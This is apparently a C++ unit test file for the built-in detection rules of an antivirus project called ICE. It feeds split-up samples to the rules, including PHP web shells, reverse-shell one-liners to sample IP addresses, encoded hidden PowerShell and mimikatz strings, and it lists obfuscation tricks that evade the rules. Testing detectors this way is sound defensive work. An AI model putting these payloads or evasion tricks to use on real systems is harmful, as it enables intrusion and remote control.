// SPDX-License-Identifier: GPL-3.0-or-later
#include "ice/builtin_rules.h"

#include <gtest/gtest.h>

#include <cstddef>
#include <cstdint>
#include <filesystem>
#include <fstream>
#include <iterator>
#include <memory>
#include <string>
#include <vector>

namespace {

using Names = std::vector<std::string>;

// Puts a sample together from two halves. In one piece, this file or the test
// program could look like malware to another antivirus, and to ICE itself.
std::string join(const std::string& first, const std::string& second)
{
    return first + second;
}

// Every letter with a zero behind it, as Windows stores text in many places.
std::string wide(const std::string& text)
{
    std::string result;
    for (const char c : text) {
        result += c;
        result += '\0';
    }
    return result;
}

// Built-in rules that are ready to use.
class Rules {
public:
    Rules(const std::vector<ice::RuleFile>& files, ice::Engine engine)
        : rules_(ice::load_rules(files, engine)), scan_(rules_->new_scan())
    {
    }

    [[nodiscard]] std::size_t size() const { return rules_->rules().size(); }

    // The names of the rules that match a text.
    [[nodiscard]] Names matches(const std::string& text) const
    {
        scan_->start(text.size());
        scan_->add(std::vector<std::uint8_t>(text.begin(), text.end()));
        Names names;
        for (const ice::RuleInfo& rule : scan_->finish()) {
            names.push_back(rule.name);
        }
        return names;
    }

private:
    std::unique_ptr<const ice::RuleEngine> rules_;
    std::unique_ptr<ice::RuleScan> scan_;
};

// The rules that both engines understand.
class BuiltinRules : public testing::Test {
protected:
    // The names of the rules that match a text. The engines have to agree.
    [[nodiscard]] Names matches(const std::string& text) const
    {
        const Names names = own_.matches(text);
        EXPECT_EQ(other_.matches(text), names) << text.substr(0, 1000);
        return names;
    }

    std::vector<ice::RuleFile> files_ = ice::builtin_rules(ice::Engine::ice);
    Rules own_{files_, ice::Engine::ice};
    Rules other_{files_, ice::default_engine};
};

TEST_F(BuiltinRules, FindTheEicarTestFile)
{
    const std::string eicar =
        join("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*");

    EXPECT_EQ(matches(eicar), Names{"eicar_test_file"});
    EXPECT_EQ(matches(eicar + " \r\n"), Names{"eicar_test_file"});
    // The standard says that these two don't count.
    EXPECT_EQ(matches("text: " + eicar), Names{});
    EXPECT_EQ(matches(eicar + std::string(61, ' ')), Names{});
}

TEST_F(BuiltinRules, FindPhpWebShells)
{
    for (const std::string& code : {
             join("<?php sys", "tem($_GET['cmd']); ?>"),
             join("<?php echo shell_ex", "ec($_REQUEST[\"c\"]); ?>"),
             join("<?php @ev", "al($_POST['password']); ?>"),
             join("<?php Pass", "Thru($_COOKIE['x']); ?>"),
             join("<?=`$_G", "ET[0]`?>"),
             join("# Write-up\n\nUpload this file:\n\n```php\n<?php sys",
                  "tem($_GET['c']); ?>\n```"),
         }) {
        EXPECT_EQ(matches(code), Names{"php_web_shell"}) << code;
    }

    EXPECT_EQ(matches("<?php system('ls -l'); $page = $_GET['page']; echo $_POST['name']; ?>"),
              Names{});
    EXPECT_EQ(matches("Never give $_GET to system(). Use escapeshellarg() first."), Names{});
}

TEST_F(BuiltinRules, FindPhpThatTakesACommandFromAWebPage)
{
    const std::string code =
        join("<?php if (isset($_REQUEST['cmd'])) { $cmd = ($_REQUEST['cmd']); sys",
             "tem($cmd); die; } ?>");

    EXPECT_EQ(matches(code), Names{"php_command_from_web_page"});

    // Far apart in a large program, both parts say little.
    EXPECT_EQ(matches(code + std::string(21'000, ' ')), Names{});
    EXPECT_EQ(matches("<?php if ($_GET['cmd'] == 'list') { exec('ls', $files); } ?>"), Names{});
}

TEST_F(BuiltinRules, FindHiddenPhpCode)
{
    EXPECT_EQ(matches(join("<?php ev", "al(base64_decode('aGVsbG8=')); ?>")),
              Names{"php_hidden_code"});
    EXPECT_EQ(matches(join("<?php ev", "al(gzinflate(base64_decode($x))); ?>")),
              Names{"php_hidden_code"});

    EXPECT_EQ(matches("<?php file_put_contents('a.png', base64_decode($image)); ?>"), Names{});
}

TEST_F(BuiltinRules, FindPhpReverseShells)
{
    EXPECT_EQ(matches(join("$shell = '/bin/sh -i'; $sock = fsock",
                           "open($ip, $port); $process = proc_open($shell, $io, $pipes);")),
              Names{"php_reverse_shell"});
    EXPECT_EQ(matches(join("$sock=fsock", "open(\"10.0.0.1\",1234);exec(\"sh <&3 >&3 2>&3\");")),
              Names{"php_reverse_shell"});

    EXPECT_EQ(matches(join("$mail = fsock", "open('mail.example.com', 25); "
                                            "proc_open('php job.php', [], $p);")),
              Names{});
}

TEST_F(BuiltinRules, FindReverseShells)
{
    for (const std::string& command : {
             join("bash -i >& /dev/", "tcp/10.10.14.2/4444 0>&1"),
             join("rm /tmp/f;mkfifo /tmp/f;",
                  "cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.2 4444 >/tmp/f"),
             join("nc -e /bin", "/bash 10.10.14.2 4444"),
             join("s.connect((\"10.0.0.1\",1234));os.dup2(",
                  "s.fileno(),0); os.dup2(s.fileno(),1)"),
             join("$sendback = (iex $data", " 2>&1 | Out-String );"),
         }) {
        EXPECT_EQ(matches(command), Names{"reverse_shell"}) << command;
    }

    EXPECT_EQ(matches("bash -c 'cat < /dev/tcp/localhost/80'; nc -l 8080; nc -e none"), Names{});
    EXPECT_EQ(matches("os.dup2(log.fileno(), 1)"), Names{});
}

TEST_F(BuiltinRules, FindHiddenPowerShellCommands)
{
    const std::string command = join("powershell.exe -nop -w hid", "den -enc JABjAGwAaQBlAG4AdAA=");

    EXPECT_EQ(matches(command), Names{"powershell_hidden_command"});
    EXPECT_EQ(matches("shortcut " + wide(command)), Names{"powershell_hidden_command"});

    EXPECT_EQ(matches("powershell -NoProfile -ExecutionPolicy Bypass -File build.ps1"), Names{});
}

TEST_F(BuiltinRules, FindMimikatz)
{
    const std::string texts =
        wide(join("mimi", "katz")) + wide(join("sekur", "lsa")) + "gentilkiwi";

    EXPECT_EQ(matches("MZ" + texts), Names{"mimikatz"});

    // A write-up about it is only a text.
    EXPECT_EQ(matches("How to use " + texts), Names{});
}

// The first scan of a whole PC with these rules reported a virtual disk with Kali
// Linux on it. That's right, because Kali comes with many attack tools. But on such
// a disk, pieces of unrelated files could add up to a finding as well.
TEST_F(BuiltinRules, SkipVirtualDisks)
{
    const std::string pieces = "MZ" + join("system", "($_GET['a']); $_REQUEST['cmd']; ") +
                               join("system", "($cmd); ") + join("eval", "(base64_decode('')); ") +
                               join("fsock", "open(); ") + join("<&3 >&3 2", ">&3; ") +
                               join("nc -e /bin", "/sh; ") +
                               join("powershell -nop -w hid", "den -enc a; ") +
                               join("mimi", "katz ") + join("sekur", "lsa ") + "gentilkiwi";

    EXPECT_EQ(matches(pieces).size(), own_.size() - 1) << "all except the EICAR rule";
    EXPECT_EQ(matches(pieces + std::string(20 * 1024 * 1024, ' ')), Names{});
}

// The weakness of simple strings: they only find code in plain text. All of these
// still work as a web shell.
TEST_F(BuiltinRules, MissDisguisedCode)
{
    EXPECT_EQ(matches(join("<?php ('sys'.", "'tem')($_GET['cmd']); ?>")), Names{});
    EXPECT_EQ(matches(join("<?php $f = 'sys'", ".'tem'; $f($_GET['cmd']); ?>")), Names{});
    EXPECT_EQ(matches(join("<?php sys", "tem /* hello */ ($_GET['cmd']); ?>")), Names{});
}

// All rules, as they are in the released version.
class AllBuiltinRules : public testing::Test {
protected:
    [[nodiscard]] Names matches(const std::string& text) const { return rules_.matches(text); }

    Rules rules_{ice::builtin_rules(), ice::default_engine};
};

// An antivirus that reports its own files would be embarrassing. And everybody who works
// on ICE while it runs in the background would get messages all the time.
TEST_F(AllBuiltinRules, DoNotMatchTheirOwnSourceCode)
{
    int files = 0;
    for (const std::string folder :
         {"apps", "docs", "engine", "fuzz", "platform", "rules", "tests", "third_party"}) {
        for (const auto& entry : std::filesystem::recursive_directory_iterator(
                 std::filesystem::path(ICE_SOURCE_FOLDER) / folder)) {
            if (entry.is_regular_file()) {
                std::ifstream file(entry.path(), std::ios::binary);
                const std::string text{std::istreambuf_iterator<char>(file),
                                       std::istreambuf_iterator<char>()};
                EXPECT_EQ(matches(text), Names{}) << entry.path();
                ++files;
            }
        }
    }
    EXPECT_GE(files, 100);
}

#ifdef ICE_YARA_X

TEST_F(AllBuiltinRules, FindFunctionNamesThatAreGluedTogether)
{
    for (const std::string& code : {
             join("<?php ('sys'.", "'tem')($_GET['cmd']); ?>"),
             join("<?php (\"pass\" . ", "\"thru\") ('id'); ?>"),
             join("<?php $f = 'sys'", ".'tem'; $f($_GET['cmd']); ?>"),
             join("<?php $f=\"s\"", ".\"y\".\"s\".\"t\".\"e\".\"m\"; $f($_POST[0]); ?>"),
         }) {
        EXPECT_EQ(matches(code), Names{"php_glued_function_name"}) << code;
    }

    EXPECT_EQ(matches("<?php $title = 'Hello ' . 'world'; echo $_GET['page']; ?>"), Names{});
    EXPECT_EQ(matches("<?php $path = 'files' . '/' . basename($_GET['name']); ?>"), Names{});
    EXPECT_EQ(matches(join("<?php $query = 'a'", " . 'b'; run($query); ?>")), Names{});
}

TEST_F(AllBuiltinRules, FindWebShellsWithGaps)
{
    for (const std::string& code : {
             join("<?php sys", "tem /* hello */ ($_GET['cmd']); ?>"),
             join("<?php sys", "tem\n\t( $_GET['cmd'] ); ?>"),
             join("<?php ev", "al( $_POST['x'] ); ?>"),
             join("<?php Shell_Ex", "ec(@$_REQUEST['x']); ?>"),
         }) {
        EXPECT_EQ(matches(code), Names{"php_web_shell_with_gaps"}) << code;
    }

    EXPECT_EQ(matches("The system ($_GET and friends) is explained below."), Names{});
    EXPECT_EQ(matches("<?php filesystem( $_GET['x'] ); ?>"), Names{});
}

TEST_F(AllBuiltinRules, FindFunctionsThatAWebPageChooses)
{
    EXPECT_EQ(matches(join("<?=$_GET[0]", "($_GET[1])?>")), Names{"php_function_from_web_page"});
    EXPECT_EQ(matches(join("<?php $_POST['f']", " ($_POST['c']); ?>")),
              Names{"php_function_from_web_page"});

    EXPECT_EQ(matches("<?php if (isset($_GET['page'])) { show($_GET['page']); } ?>"), Names{});
}

// There is always another trick, and that's the reason for stage 3. Can you write a
// rule that finds one of these, without a false alarm?
TEST_F(AllBuiltinRules, MissOtherTricks)
{
    EXPECT_EQ(matches("<?php strrev('metsys')($_GET['cmd']); ?>"), Names{});
    EXPECT_EQ(matches("<?php $f = 'sys'; $f .= 'tem'; $f($_GET['cmd']); ?>"), Names{});
    EXPECT_EQ(matches("<?php $f = \"\\x73ystem\"; $f($_GET['cmd']); ?>"), Names{});
}

#endif

} // namespace
